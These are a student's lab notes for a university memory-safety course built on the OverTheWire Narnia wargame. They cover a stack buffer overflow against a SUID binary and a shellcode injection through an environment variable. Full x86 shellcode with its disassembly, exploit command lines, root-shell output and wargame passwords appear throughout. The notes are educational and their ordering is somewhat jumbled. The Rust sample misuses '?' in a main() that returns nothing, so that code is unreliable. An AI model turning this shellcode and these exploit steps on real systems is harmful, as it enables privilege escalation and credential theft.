# Narnia0

In this [lab](https://labs-96bb6e.pages.gitlab.kuleuven.be/lab_memsafety/narnia0/) we will learn how to login to a Linux machine. We guide you through the login process and get to know the system. Try to run the commands without looking at the results yet, check the hints if you are stuck. From the next lab onwards we will provide less hints.


```bash
$ ssh narnia1@narnia.labs.overthewire.org -p 2226
                                                _       
                         _ __   __ _ _ __ _ __ (_) __ _ 
                        | '_ \ / _` | '__| '_ \| |/ _` |
                        | | | | (_| | |  | | | | | (_| |
                        |_| |_|\__,_|_|  |_| |_|_|\__,_|
                                                        

                      This is an OverTheWire game server. 
            More information on http://www.overthewire.org/wargames

backend: gibson-1
narnia1@narnia.labs.overthewire.org's password: 

```



## Summary




## LEt's get started

### Login
SSH Information
```bash
Host: narnia.labs.overthewire.org
Port: 2226
Username: narnia1
Password: O8dJypubLr
```


## 1. The sourcecode
Immediately go and have a look at the sourcecode for narnia1.
```bash
cd /narnia
cat narnia1.c
```

Main idea :
- This exploit worked ONLY when memory was executable
- Mimics the `passwd` binary with owner narnia2 (root). But narnia1 (user) needs to be able to run it to change its own password. 
- Artificially narnia1 is the owner of the .c code, usually attackers need to reverse engineer the binaries to find exploits.

Flow !
- Attacker stores escalation-of-privilege code as string inside ENV.
- run a SUID binary as another user 
- the binary now runs the shellcode inside the env we put earlier
- we have opened a shell with full privileges as another user.

```c
#include <stdio.h>

int main(){
    // 1. Declare `ret` as a function pointer (uninitialized — just an 8-byte slot on stack)
    int (*ret)();

    // 2. Check if the EGG environment variable is unset in THIS process
    if(getenv("EGG")==NULL){
        // 3. If unset, print message and exit (handled above)
        printf("Give me something to execute at the env-variable EGG\n");
        exit(1);
    }

    // 4. Point the function pointer to the ADDRESS of EGG's value in env segment
    printf("Trying to execute EGG!\n");
    ret = getenv("EGG");

    // If EGG contains shellcode → spawns shell WITH THIS BINARY'S PRIVILEGES (narnia2)
    ret();

    return 0;
}
```
Unfinished function :
1. Declare `ret` as a function pointer thats uninitilaized (simple slot to hold an address).
2. Check if the EGG environement variable is unset.
3. If unset, prints to the user the status.
4. `getenv("EGG")` reads attacker-controller data from env segment.
4. Points the emtpy function pointer to the EGG address.
5. `ret()` now executes the data within `EGG` as code with SUID privileges (narnia2).


Vulnerability :
- `getenv()` returns `* char`, but then its assigned to a function pointer.
- this is a type mismatch in C.


```bash
$ ls -la /narnia/
-r-sr-x---  1 narnia2 narnia1 14880 Oct 25 13:39 narnia1
-r--r-----  1 narnia1 narnia1  1053 Oct 25 13:39 narnia1.c
```
--> note that the binary is owned by narnia2, and group narnia1.
--> AND the SUID bit `s` is set, this means the group can run as the owner.

### Env variables
Env vars are Key-value strings stored in every process's memory by the kernel. Used for configuration, paths, user info, etc.
- They live outside the stack and heap.
- **Inherited** by child processes (including SUID binaries)
- **Writable** by any process (`export`, `putenv`, `setenv`)

```bash
export EGG='Hello World!'   # Set in current shell (no privileges needed)
echo $EGG                   # Read value
env                         # List all env vars
env | grep EGG              # Filter
unset EGG                   # Remove
```
-> what if we put malicious code as data string in it ? And try to execute it ?


### Attack flow :
1. Log in as narnia1 (just logged in with password).
2. Attacker (with no priviliges) sets an env var that holds data strings containing code to spawn a shell.
    - No special priv - any user can do it.
    - Shellcode lives in narnia1's env segment ! 
2. Attacker runs the SUID binary as narnia2


### Modern protections
This only worked between 1995-2005 when data was executable (NX/DEP) and no ASLR, today :
- NX / DEP: memory may be non-executable.
- ASLR: addresses are randomized.
- Stack canaries: detect stack overwrites.
- PIE: binary loaded at randomized base.
- RELRO: protects relocation/GOT data.




### Create the Exploit
First we need to set the EGG env variable to be the exact bytes :
```bash
# Won't work, the shell will store the literal characters : \  x  e  b  \  x  1  1  \  x  5  e
export EGG='\xeb\x11\x5e'
```
-> so we can't just type them, we need to write a small helper program :
1. Write a small program that outputs the exact bytes we need to stdout
2. set its output to EGG by running it (pipe).
-> we do this in the `/tmp` folder, `/narnia` is read-only !


```bash
# Create a temporary file
mktemp

# example output : /tmp/tmp.TDtqOY8c1c

# make it a .c
mv /tmp/tmp.TDtqOY8c1c /tmp/tmp.TDtqOY8c1c.c

# put in the shellcode - see later
nano /tmp/tmp.TDtqOY8c1c.c

# compile it into a binary
gcc /tmp/tmp.TDtqOY8c1c.c -o /tmp/tmp.TDtqOY8c1c


# fill the env var with the helpers output
export EGG=`/tmp/tmp.TDtqOY8c1c`


# 
narnia1@narnia:/tmp$ /narnia/narnia1
Trying to execute EGG!
bash-5.3$ whoami
narnia2
bash-5.3$ cat /etc/narnia_pass/narnia2
0h8Tj5fxbv

```






### The shellcode
Get the shellcode from https://shell-storm.org/shellcode/files/shellcode-607.html (website full of hacks)
```c
/*

Title: 	Linux x86 - polymorphic execve("/bin/bash", ["/bin/bash", "-p"], NULL) - 57 bytes
Author:	Jonathan Salwan
Mail:	submit@shell-storm.org
Web:	http://www.shell-storm.org

!Database of Shellcodes http://www.shell-storm.org/shellcode/


sh sets (euid, egid) to (uid, gid) if -p not supplied and uid < 100
Read more: http://www.faqs.org/faqs/unix-faq/shell/bash/#ixzz0mzPmJC49

Based on http://www.shell-storm.org/shellcode/files/shellcode-606.php
*/

#include <stdio.h>

char shellcode[] = "\xeb\x11\x5e\x31\xc9\xb1\x21\x80"
		   "\x6c\x0e\xff\x01\x80\xe9\x01\x75"
  		   "\xf6\xeb\x05\xe8\xea\xff\xff\xff"
		   "\x6b\x0c\x59\x9a\x53\x67\x69\x2e"
		   "\x71\x8a\xe2\x53\x6b\x69\x69\x30"
		   "\x63\x62\x74\x69\x30\x63\x6a\x6f"
		   "\x8a\xe4\x53\x52\x54\x8a\xe2\xce"
		   "\x81";

int main(int argc, char *argv[])
{
       	fprintf(stdout,"Length: %d\n",strlen(shellcode));
	(*(void(*)()) shellcode)();       
}
```
Understanding the shell code is useful for understanding why this works but not required for the exam.
In short:
- The payload (= the code we want to inject) writes NUL (0x00) bytes into memory when executed (see below), which are C string terminators.
- Any 0x00 in the payload would truncate it (C stops at 0x00 with reading a string), so we needed to encode it, in this case we added +1 to every of the 33 bytes, in this way we 'encrypt' our malicious code.


So decoding the payload requires to subtract 1 from every value of the 33 bytes (=size of the payload).
That's exactly what this code does:
```c
eb 11              jmp short +0x11
                   ; jump forward 17 bytes to the call instruction; part of the jmp/call/pop position-independent trick

5e                 pop esi
                   ; ESI <- address of encoded data (pop return address pushed by call)

31 c9              xor ecx, ecx
                   ; ECX = 0

b1 21              mov cl, 0x21
                   ; CL = 33: number of bytes to decode

80 6c 0e ff 01     sub byte ptr [esi + ecx - 1], 0x01
                   ; decode step: subtract 1 from byte at [ESI + CL - 1]

80 e9 01           sub cl, 0x01
                   ; decrement CL (part of the loop control)

75 f6              jne back-to-decode
                   ; loop while CL != 0

eb 05              jmp short +0x5
                   ; continue jmp/call/pop sequence, jump over the next call instruction to our now decoded payload

e8 ea ff ff ff     call  (back to pop target, this is a rel32 call to -22 bytes, 0xFFFFFFEA = -22)
                   ; pushes address of encoded-data onto stack (so pop esi gets it)

6b 0c 59 9a 53 67  ; (start of 33 encoded bytes, the ENCODED PAYLOAD)
69 2e 71 8a e2 53
6b 69 69 30 63 62
74 69 30 63 6a 6f
8a e4 53 52 54 8a
e2 ce 81
                   ; 33 bytes of encoded data (each byte has been incremented by 1).
                   ; After the decoder loop runs, each of these bytes becomes (byte - 1)
                   ; and form the actual executable payload.
```




### Decoded payload
This is the code that gets executed in the end, it does a system call using execve and calls /bin/bash -p
-p makes sure permissions get transferred, so we run the bash as narnia2 (remember the 's' permission for setuid).

You first see the code building the -p argument in ecx and the /bin/bash in ebx
Next it pushes both on the stack and points esp to ecx, which is the beginning of this newly created array ["/bin/bash","-p",NULL].
The last command executes the syscall.
```c
6a 0b              push 0x0b
                   ; push syscall number 11 (execve)

58                 pop eax
                   ; eax = 11 (sys_execve)

99                 cdq
                   ; edx = 0

52                 push edx
                   ; push NULL (string/argv terminator)

66 68 2d 70        pushw 0x702d
                   ; push "-p" (little-endian two-byte push)

89 e1              mov ecx, esp
                   ; ecx -> pointer to "-p"

52                 push edx
                   ; push NULL (end of pointer list)

6a 68              push 0x68
                   ; part of building "/bash" on the stack, this is the "h", but padded with 3 NULs 0x00

68 2f 62 61 73     push 0x7361622f
                   ; push "/bas"

68 2f 62 69 6e     push 0x6e69622f
                   ; push "/bin"

89 e3              mov ebx, esp
                   ; ebx -> pointer to "/bin/bash" (filename)

52                 push edx
                   ; push NULL (argv terminator)

51                 push ecx
                   ; push pointer to "-p"

53                 push ebx
                   ; push pointer to "/bin/bash"

89 e1              mov ecx, esp
                   ; ecx -> argv array pointer (["/bin/bash","-p",NULL])

cd 80              int 0x80
                   ; syscall: execve(ebx, ecx, edx) => execve("/bin/bash", argv, NULL)
```












---
## 1. Get to know the system
Let us start by getting to know the system in which we are working.

We can check which user we are and what the operating system is by running the following commands:

### Q1. What is the output of the following commands?
```bash
narnia0@narnia:~$ whoami                # narnia0
narnia0@narnia:~$ cat /etc/os-release   # Ubuntu 26.04.1 LTS
narnia0@narnia:~$ lscpu                 # Intel(R) Xeon(R) Platinum 8259CL CPU @ 2.50GHz
```
- whoami : prints which user we are logged in as.
- cat /etc/os-release : prints the os version.
- lscpu : prints cpu architecture, model, threads, cores, ... 


Now we continue to get to know the system.
```bash
narnia0@narnia:~$ pwd                             # Print current directory.
narnia0@narnia:~$ ls                              # List files in the current directory, empty!?
```

#### Q2. How can you list all files in the current directory and check the permissions for each file? (HINT: ls --help)
Remember : 
- `d rwx r-x r-x` gives us information about the permissions.
- The first letter indicates the type of file (d = directory, - = file).
- The first set of 'rwx' is the permission for the user(owner), the second for the group and the third for other users.
- If there is a "-" it means that the permission is not set.
- The third column indicates owner (user) name while the fourth indicates group name. The permissions are: (r)read, (w)write, e(x)ecute

Answer :
- `ls -la`
```bash
narnia0@narnia:~$ ls -la
total 20
drwxr-xr-x   2 root root 4096 Oct 25 13:39 .
drwxr-xr-x 150 root root 4096 Oct 25 13:40 ..
-rw-r--r--   1 root root  220 Feb 13  2026 .bash_logout
-rw-r--r--   1 root root 3851 Oct 25 13:21 .bashrc
-rw-r--r--   1 root root  807 Feb 13  2026 .profile
```


There seem to be no interesting files in the current directory. Let us go and find something interesting!

Generally, the root directory is the directory that is the highest level in the directory tree.

In Ubuntu:
|directory	|what it is|
|-----------|----------|
|/	|is the root directory|
|/etc|	is a folder that contains configuration files|

#### Q3. Have a look in the root directory and the /etc folder. There is something interesting in the /etc folder.
```bash
# Look at the root folder
ls /

# Look at the /etc folder
ls /etc

# Found the file that stores the passwords !
narnia0@narnia:~$ ls /etc | grep narnia_pass
narnia_pass
```



#### Q4. Have a look in that directory try to read the content of the files. Have a look at the permissions of the files.
```bash
# List files inside the directory
narnia0@narnia:~$ ls /etc/narnia_pass/
narnia0  narnia1  narnia2  narnia3  narnia4  narnia5  narnia6  narnia7  narnia8  narnia9
# try and read the password for narnia0 (the user we are logged in as)
narnia0@narnia:~$ cat /etc/narnia_pass/narnia0
narnia0
# try to read other users password - permission denied
narnia0@narnia:~$ cat /etc/narnia_pass/narnia1
cat: /etc/narnia_pass/narnia1: Permission denied
narnia0@narnia:~$ cat /etc/narnia_pass/narnia2
cat: /etc/narnia_pass/narnia2: Permission denied
# list permisions, we only have permissions for our own user
narnia0@narnia:~$ ls -la /etc/narnia_pass/
total 56
drwxr-xr-x   2 root    root     4096 Oct 25 13:39 .
drwxr-xr-x 128 root    root    12288 Nov  1 13:23 ..
-r--------   1 narnia0 narnia0     8 Oct 25 13:39 narnia0
-r--------   1 narnia1 narnia1    11 Oct 25 13:39 narnia1
-r--------   1 narnia2 narnia2    11 Oct 25 13:39 narnia2
-r--------   1 narnia3 narnia3    11 Oct 25 13:39 narnia3
-r--------   1 narnia4 narnia4    11 Oct 25 13:39 narnia4
-r--------   1 narnia5 narnia5    11 Oct 25 13:39 narnia5
-r--------   1 narnia6 narnia6    11 Oct 25 13:39 narnia6
-r--------   1 narnia7 narnia7    11 Oct 25 13:39 narnia7
-r--------   1 narnia8 narnia8    11 Oct 25 13:39 narnia8
-r--------   1 narnia9 narnia9    11 Oct 25 13:39 narnia9
```


---
## 2. Try to find a way to read those files


#### Q2.1 - There is another interesting folder in the root directory. Try to find it.
```bash
narnia0@narnia:~$ ls -la /narnia/
-r-sr-x---  1 narnia1 narnia0 15040 Oct 25 13:39 narnia0
-r--r-----  1 narnia0 narnia0  1250 Oct 25 13:39 narnia0.c
...
```
Notes : 
```bash
narnia0 : 
    - is a regular file      : -
    - owner                  : narnia1
    - owner permissions      : r-s      # 
    - group owner            : narnia0
    - g.o. permissions       : r-x      # read and execute
    - permissions for others : ---      # no permissions
```
This means that we (narnia0) as the group owner, can read and execute this file, but not modify it.

Sources : 
- File permissions : https://linuxhandbook.com/linux-file-permissions/
- SUID, GUID : https://linuxhandbook.com/suid-sgid-sticky-bit/


### Quick overview:
SUID : 
- When the SUID bit is set on an executable file, this means that the file will be executed with the same permissions as the owner of the executable file.

ex.
```bash
vass@NightBlue:~$ ls -l /usr/bin/passwd
-rwsr-xr-x. 1 root root 91736 Jul 29  2025 /usr/bin/passwd
```
-> This means that any user running the passwd command will be running it with the same permission as root.
- the passwd command needs to be runnable by any user for them to change their own password.
- but this command thus need to edit files like `/etc/passwd`, `/etc/shadow`, which are owned by root and only modifiable by root.
- This is what SUID fixes.

- Note that the passwd command still checks the UID of th user running the command with the UID of the user whose password is being modified, so you cannot change other's password.

- `Conclusion :` SUID allows a file to be executed with the same permissions as the owner of the file. 


```bash
# set the suid
chmod u+s file_name

# remove it
chmod u-s test.txt

# find all files with suid set 
find / -perm /4000

```
Note :
- if the file initially doesn't have any permission to be ran, and we still add SUID, it will show a capital S. This is an error and tells us to fix it.


**SGID :**
- Same as suid, but gives the same permissions to any user running the file as the group owner and not the file owner.
- useful for directories handling : files created inside this directory will get the same group ownership as main directory (not the group ownership of the user that created the files and directories). 
```bash
# set the sgid
chmod g+s directory_name

# remove it
chmod g-s folder

# find all files with sgid set 
find . -perm /2000
```


**Sticky bit :**
- when set on a directory, all the files in the directory can only be deleted or renamed by the file owners only or the root.
- typically set on `/tmp`:
```bash
vass@NightBlue:~$ ls -ld /tmp
drwxrwxrwt. 29 root root 800 Nov 12 12:10 /tmp
```
- notice it has `t` on the same place we expect to see `x` or `-` for other permissions.
- This means that a user (except root) cannot delete the temporary files created by other users in the /tmp directory.
```bash
# set the sticky bit
chmod +t my_dir

# remove it
chmod -t my_dir

# find all files with sticky bit set 
find . -perm /1000
```

#### Summary
<img src="../img/suid.png" widht="70%">



---
## 3. The crux of the matter
You might also have noticed there is an 's' in the permissions, this indicates `setuid` or `setgid` permission bit has been set. In this case it is the setuid permission bit since we see the 's' in the user permissions.
(When the 's' is in the group permissions, it is the setgid permission bit.)

Remember that :
```bash
-r-sr-x---  1 narnia1 narnia0 15040 Oct 25 13:39 narnia0
```
- the s here means SUID, meaning any user running this file will run it as the file owner.
- so narnia0 can run this file as narnia1
- note that 'others' has no permissions to run this file anyway, so only the g.o. can really run this file as the owner.


The result of this permission is that if we run narnia0, we will run it as if we have the permission of narnia1 (the user/owner). This makes it interesting for us because narnia1 has access to the password file. If we can find an exploit (= take advantage of a vulnerability in the source code) for this narnia0 executable, we might get to the password for user narnia1.

This source code contains a vulnerability that will allow us to read the password for user narnia1.

> Negligence?!
You might wonder why one could be so negligent to give highter permissions (eg. root) to a file. Well if you have ever built Kernel Drivers (RnD Embedded Developers 😉), then you know that to be able to access certain hardware devices, you need more permissions. Before the current access control system (udevadm) existed, people tended to solve this issue by using the s-bit. There are still use cases where the s-bit is useful, but that goes beyond the scope of this course.


## 4. The quest for the vulnerability
Last year, in the course Operating Systems, we learned about different ways to read from the input. We mentioned briefly you should be careful. This is the moment where we will learn about the dangers of reading from the input.

Have a look at the source code of narnia0.

```bash
narnia0@narnia:/narnia$ cat narnia0.c
```
Output :
```c
/*
   This program is free software; you can redistribute it and/or modify
   it under the terms of the GNU General Public License as published by
   the Free Software Foundation; either version 2 of the License, or
   (at your option) any later version.

   This program is distributed in the hope that it will be useful,
   but WITHOUT ANY WARRANTY; without even the implied warranty of
   MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
   GNU General Public License for more details.

   You should have received a copy of the GNU General Public License
   along with this program; if not, write to the Free Software
   Foundation, Inc., 51 Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
   */
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main(){
    long val=0x41414141;        // 32-bit int hexadecimal "AAAA"
    char buf[20];               // 20-byte character array on stack

    printf("Correct val's value from 0x41414141 -> 0xdeadbeef!\n");
    printf("Here is your chance: ");
    scanf("%24s",&buf);                 // user input, 24-bytes

    printf("buf: %s\n",buf);
    printf("val: 0x%08x\n",val);    // print the overflow in val

    if(val==0xdeadbeef){                // if sucessfully overflowed
        setreuid(geteuid(),geteuid());  // sets euid and reuid to root
        system("/bin/sh");
    }
    else {
        printf("WAY OFF!!!!\n");
        exit(1);
    }

    return 0;
}
```
Notes :
- RUID (Real UID), EUID (Effective UID), SUID (Saved UID)
- ex. Alice runs `sudo`. The process has RUID=Alice and EUID=root.
- `getuid()` returns the euid in the current context (RUID in normal binary, returns 0-root in a setuid-root binary).
- `setreuid(RUID, EUID)` is an atomic way of setting at the same time RUID and EUID.
- but only root can call it OR if SUID=root (bc binary is setuid-root) 



### Q4.1 - What happens? Q4.2 - Look for the vulnerability.
Vulnerability - buffer overflow :
1. Declare val with "AAAA". This is the value we need to overflow.
2. Declare a 20-byte array in the stack (right next to val). Stack grows up !
3. scanf() prompts the user and reads up to 24 bytes into a 20-byte buffer, so a 24-byte input overflows by 4 bytes exactly into val.
4. Sending 20 bytes of filler + `\xef\xbe\xad\xde` (little-endian for 0xdeadbeef) makes val == 0xdeadbeef.
5. If done right we can write into `val` the 0xdeadbeef string, if we suceed


Vulnerability - privilege escalation : 
Completely separate from the prev vulnerability.
1. Binary is called with setuid root.  This makes the kernel launch it with RUID = caller (e.g., 1000), EUID = 0, SUID = 0.
2. Normally setuid functions do EUID=RUID after startup, this exploit doesn't. So EUID stays root (0).
3. `setreuid(0, 0)` normalizes RUID also to 0. This is allowed because SUID=0.
4. Without this normalization, `system("/bin/sh")` would spawn a shell with RUID=1000, EUID=0; the shell detects the mismatch and drops EUID back to 1000, giving the attacker only a user shell.
5. With normalization, the shell inherits RUID=EUID=0 → root shell.


```bash
setreuid(geteuid(),geteuid());
- geteuid() = 0, root. # since the binary runs as temporary root with SUID !
-  setreuid(0, 0)   # give ourselves full root IDs
```
- Important to have both EUID and RUID equal, the `system("/bin/sh")` will check which user (RUID) launches a shell, we want a root shell, not user shell.



Notes :
- even worse, scanf is unbounded by default, `scanf("%s",buf);` could send like 10MB and stack memory.
- Every setuid-root exploit from 2000 to 2010 ended with `setreuid(geteuid(), geteuid()); system("/bin/sh");`.



### Get stack information
Use gdb to get information about the stack. Useful commands:
- start: starts the program
- ni: executes the next instruction
- info proc mappings: A way to see the memory regions mapped by a process.
- x/20x $esp: prints 20 units at address $esp in hex using the default unit size (word; usually 4 bytes on x86). So you’ll see 20 words (4-byte values) in hex.

#### GDB - General Debugger
GDB is a debugger. It runs the program one machine instruction at a time, lets us stop it at any point, and lets us inspect everything — registers, memory, stack, variables — as if the program were frozen in time.


### Q4.4 - Use gdb to inspect the stack while running the exploit
```bash
# Open the debugger
narnia0@narnia:~$ gdb /narnia/narnia0 

# Start : load prg in memory, set tmp breakpoint (program is now frozen !)
(gdb) start

# Step forward - next instruction (ni) runs one machine instruction each time
(gdb) ni

ni
ni
ni
ni
# ... 12x in total
# enter 'BBBBBBBBBBBBBBBBBBBABCD' (20x 'B')
x/20x $esp # esp = Extended Stack Pointer
(gdb) x/20x $esp
0xffffd364: 0x0804a051  0xffffd36c  0x42424242  0x42424242
0xffffd374: 0x42424242  0x42424242  0x42424242  0x44434241
0xffffd384: 0xf7fade00  0x00000000  0xf7da1cb9  0x00000001
0xffffd394: 0xffffd444  0xffffd44c  0xffffd3b0  0xf7fade34
0xffffd3a4: 0x080490dd  0x00000001  0xffffd444  0xf7fade34
quit

```
So we need to find a way to **overwrite the value on the stack next to buf with the value 0xdeadbeef**.
We can see in the previous debug screen that we are able to overwrite the value on the stack next to buf, which is val.

We could use python to do this or printf, but we can also use the echo command:
0xdeadbeef needs to be written in little endian format, which is: 0xefbeadde

The command echo -e will encode the hexadecimal values in the string.
Using the pipe symbol | sends the output of the echo command to the input of the next program.
(echo -e "Hello World")|myprogram

```bash
# 1. val must be 20-byte filler + 0xdeadbeef in little endian ()
echo -e 'xxxxxxxxxxxxxxxxxxxx\xef\xbe\xad\xde'   # -e tells to interpret backslash
# \xef\xbe\xad\xde becomes 4 raw bytes: 0xEF, 0xBE, 0xAD, 0xDE.

# 2. Subshell, run cat after echo, without it, echo runs, opens the shell, but closes the pipe
(echo -e 'xxxxxxxxxxxxxxxxxxxx\xef\xbe\xad\xde'; cat)
# this maintains the function running. Cat will read anything we write in the terminal, and write it to stdout (shell)

# 3. Pipe - feeds the output to a specific file.
(echo -e 'xxxxxxxxxxxxxxxxxxxx\xef\xbe\xad\xde'; cat) | ./narnia0
```

Running the xploit :

```bash
# Pipe the output of this print into the exe
narnia0@narnia:/narnia$ (echo -e 'xxxxxxxxxxxxxxxxxxxx\xef\xbe\xad\xde'; cat) | ./narnia0
Correct val\'s value from 0x41414141 -> 0xdeadbeef!
Here is your chance: buf: xxxxxxxxxxxxxxxxxxxxﾭ�
val: 0xdeadbeef

# This outputs a blinking underscore, the function is still running, but opened a root shell !
_

# Now we can try to run commands :
whoami
narnia1
```
-> Exploit worked, we are logged in as narnia1 using privilege escalation !



---

## 5. The exploit works!
We have entered the /bin/sh program!
```bash
# Test which user we are.
whoami
narnia1

# Read the password for narnia1, unlocking the next step of the tutorial
cat /etc/narnia_pass/narnia1
O8dJypubLr
```


## 5. Rust
Ok, now you have exploited the vulnerability which was found in the C code.
If you have not yet installed Rust, you can follow this tutorial.
Let's write a Rust program to try the same. For the getuid/setuid we will use the Rust standard library.
We make val mutable, so we can overwrite it.

### 1. Install rust (Linux)
```bash
# Check if not already intstalled
rustc --version
cargo --version

# if not install it
curl --proto '=https' --tlsv1.2 https://sh.rustup.rs -sSf | sh


# Create the project 
cargo new rust_narnia
cd rust_narnia
```

Then add some dependencies into `Cargo.toml`
```bash
[dependencies]
libc = "0.2"
```


Now run the `main.rs` : 
```bash
# Fast debug run
cargo run

# To try the exploit and be able to pipe the echo, must build the release first
cargo build --release


# Then try same buffer overflow
printf 'xxxxxxxxxxxxxxxxxxxxABCD\n' | ./target/release/rust-narnia

```

What it does - the same as the C code :
1. Initialize val to 0x41414141.
2. Prompt the user for input.
3. Read input into a buffer.
4. If val is now 0xdeadbeef, spawn a shell.
5. Otherwise print "WAY OFF!!!!" and exit.

But its implementation is different :
- input is a heap-allocated growable String, not a fixed stack array.
- val is a separate u32 variable with no adjacency guarantee to input.
- The only way input bytes reach val is if the programmer explicitly writes them there — and they don't.
- Therefore the overflow attack has no target.

1. `let mut val: u32 = 0x4141_4141;`
- `let` : binds a name to a value
- `mut` : allows the variable to be reassigned (static by default).
- `: u32` : Type annotation. Without it, the compiler would infer the type from the literal 0x4141_4141
-> Binds the name val to a mutable 32-bit unsigned integer with initial value 0x41414141

2. `let mut input = String::new();`
- `String` : A heap-allocated, growable, UTF-8-encoded string type from the standard library. It's the Rust equivalent of a C++ std::string or Java StringBuilder — not a C char[].
    - Heap not stack, so there's no adjacent variable to write into
    - Forces UTF-8 
- `::new()` : method from String class. It creates an empty String


3. `io::stdin().read_line(&mut input)?;`
- `io::stdin()` :  function in the io module that returns a handle to standard input. (basically our user input, like scanf in C, but in Rust there are type and length checks forced).
- `.read_line(...)` : reads from stdin until a newline (\n) or until EOF, then appends stdin bytes into the target buffer.
- `&mut input` : the buffer read_line() writes into.
- `&mut` : mutable reference (borrow), this way read_line can write into the variable but only temporarily (+thread safe) 
- `?` : error propagation. similar to try-catch block. It means if this line errors, throw a panic and return the function (here main) immediatly.


Why is this safe? 
- The String has extensive internal checks before writing (enough capacity ? reallocate buffer if needed, update len...)
- The write is bounded by String own invariants, we literally cannot write out of bounds through this API. 




```bash
use std::io::{self, Write};
use std::process::{self, Command};
use libc::{uid_t, geteuid, setreuid};
use std::os::raw::c_int;

/// Attempt to set real and effective UID to the current effective UID.
/// This wraps the unsafe libc call and returns an io::Error on failure.
fn set_reuid_to_euid() -> io::Result<()> {
    unsafe {
        let euid: uid_t = geteuid();
        let ret: c_int = setreuid(euid, euid);
        if ret != 0 {
            return Err(io::Error::last_os_error());
        }
    }
    Ok(())
}

fn main() {
    // same initial value as the C program
    let mut val: u32 = 0x4141_4141;

    println!("Correct val's value from 0x41414141 -> 0xdeadbeef!");
    print!("Here is your chance: ");
    io::stdout().flush().expect("failed to flush stdout");

    // Read the entire line from stdin
    let mut input = String::new();
    io::stdin().read_line(&mut input)?;
    // let input = input.trim_end_matches(&['\n', '\r'][..]); // &str view, no allocation

    // Use the input as-is (no length check / truncation)
    println!("buf: {}", input);
    println!("val: 0x{:08x}", val);

    if val == 0xdeadbeef {
        set_reuid_to_euid()?;                 // propagate error if it fails
        let status = Command::new("/bin/sh").status()?; // propagate spawn errors
        eprintln!("shell exited with: {}", status);
    } else {
        println!("WAY OFF!!!!");
        std::process::exit(1);
    }
    Ok(())
}

```















---- end